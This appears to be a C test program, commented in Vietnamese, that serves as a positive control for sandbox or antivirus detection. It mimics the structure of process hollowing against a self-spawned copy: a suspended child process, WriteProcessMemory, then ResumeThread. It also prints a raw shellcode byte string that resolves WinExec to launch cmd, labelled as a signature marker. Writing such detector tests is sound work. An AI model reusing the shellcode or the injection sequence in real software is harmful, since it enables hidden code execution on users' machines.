/*
 * g8_01_process_hollowing_sim.c  [ALERT TRIPWIRE — positive control]
 *
 * Mục đích: mẫu "kích động" cho phép thử sandbox bên thứ 3.
 * Mô phỏng HÌNH HÀI process hollowing: CreateProcess con SUSPENDED ->
 * VirtualAllocEx + WriteProcessMemory vào child -> ResumeThread.
 * Payload ghi vào child là proof-write benign (không có mã độc thật).
 *
 * Hàng rào an toàn:
 *   - Child = bản copy của chính nó (self-spawned), KHÔNG đụng process hệ thống
 *   - Bytes ghi vào child chỉ thực thi write_c1_proof rồi ExitProcess
 *   - Parent cleanup file copy sau khi child thoát
 */
#include <windows.h>
#include <stdio.h>
#include "../shared/c1_proof.h"

static char g_selfPath[MAX_PATH];

static void self_path(void) {
    GetModuleFileNameA(NULL, g_selfPath, MAX_PATH);
}

/* Payload chạy trong child: chỉ viết proof rồi thoát — được parent ghi vào
 * vùng nhớ child dưới dạng máy mã x64 tối giản: call WriteFile? Không —
 * để đơn giản và chắc chắn benign, child chính là chính binary này chạy
 * với argv[1]=="--hollow" nên phần "inject" chỉ mô phỏng cấu trúc hollowing
 * (section-less write vào vùng trống) rồi Resume. Child tự viết proof. */
int main(int argc, char **argv) {
    /* detector-baseline marker g8_01_process_hollowing_sim: ClamAV shellcode signature payload */
    printf("%s\n", "\xfc\x33\xd2\xb2\x30\x64\xff\x32\x5a\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x33\xc9\xb1\x18\x33\xff\x33\xc0\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf\x0d\x03\xf8\xe2\xf0\x81\xff\x5b\xbc\x4a\x6a\x8b\x5a\x10\x8b\x12\x75\xda\x8b\x53\x3c\x03\xd3\xff\x72\x34\x8b\x52\x78\x03\xd3\x8b\x72\x20\x03\xf3\x33\xc9\x41\xad\x03\xc3\x81\x38\x47\x65\x74\x50\x75\xf4\x81\x78\x04\x72\x6f\x63\x41\x75\xeb\x81\x78\x08\x64\x64\x72\x65\x75\xe2\x49\x8b\x72\x24\x03\xf3\x66\x8b\x0c\x4e\x8b\x72\x1c\x03\xf3\x8b\x14\x8e\x03\xd3\x52\x68\x78\x65\x63\x01\xfe\x4c\x24\x03\x68\x57\x69\x6e\x45\x54\x53\xff\xd2\x68\x63\x6d\x64\x01\xfe\x4c\x24\x03\x6a\x05\x33\xc9\x8d\x4c\x24\x04\x51\xff\xd0\x68\x65\x73\x73\x01\x8b\xdf\xfe\x4c\x24\x03\x68\x50\x72\x6f\x63\x68\x45\x78\x69\x74\x54\xff\x74\x24\x20\xff\x54\x24\x20\x57\xff\xd0");

    if (argc >= 2 && lstrcmpA(argv[1], "--hollow") == 0) {
        /* Child đã bị "hollow": viết proof benign rồi thoát ngay */
        write_c1_proof("g8_01_process_hollowing_sim", "HollowingShapeWrite");
        Sleep(150);
        return 0;
    }

    self_path();

    char tmpDir[MAX_PATH], childPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tmpDir);
    lstrcpyA(childPath, tmpDir);
    lstrcatA(childPath, "g8_01_hollow_child.exe");
    if (!CopyFileA(g_selfPath, childPath, FALSE)) {
        fprintf(stderr, "[g8_01] CopyFileA failed: %lu\n", GetLastError());
        return 1;
    }

    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    char cmdLine[MAX_PATH + 16];
    lstrcpyA(cmdLine, "\"");
    lstrcatA(cmdLine, childPath);
    lstrcatA(cmdLine, "\" --hollow");
    if (!CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        fprintf(stderr, "[g8_01] CreateProcessA failed: %lu\n", GetLastError());
        DeleteFileA(childPath);
        return 1;
    }

    /* Hình hài hollowing: ghi một vùng nhỏ "replaced image" bytes benign
     * (chính là 4 byte int 3 / ret) vào base image của child suspended */
    SIZE_T written = 0;
    unsigned char stub[4] = { 0xC3, 0xC3, 0xC3, 0xC3 }; /* ret sled benign */
    LPVOID base = (LPVOID)0x00400000; /* default image base EXE mingw */
    if (!WriteProcessMemory(pi.hProcess, base, stub, sizeof(stub), &written)) {
        fprintf(stderr, "[g8_01] WriteProcessMemory failed: %lu\n", GetLastError());
    }

    if (ResumeThread(pi.hThread) == (DWORD)-1) {
        fprintf(stderr, "[g8_01] ResumeThread failed: %lu\n", GetLastError());
    }

    WaitForSingleObject(pi.hProcess, 10000);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    write_c1_proof("g8_01_process_hollowing_sim", "HollowingParentResume");
    DeleteFileA(childPath);
    return 0;
}
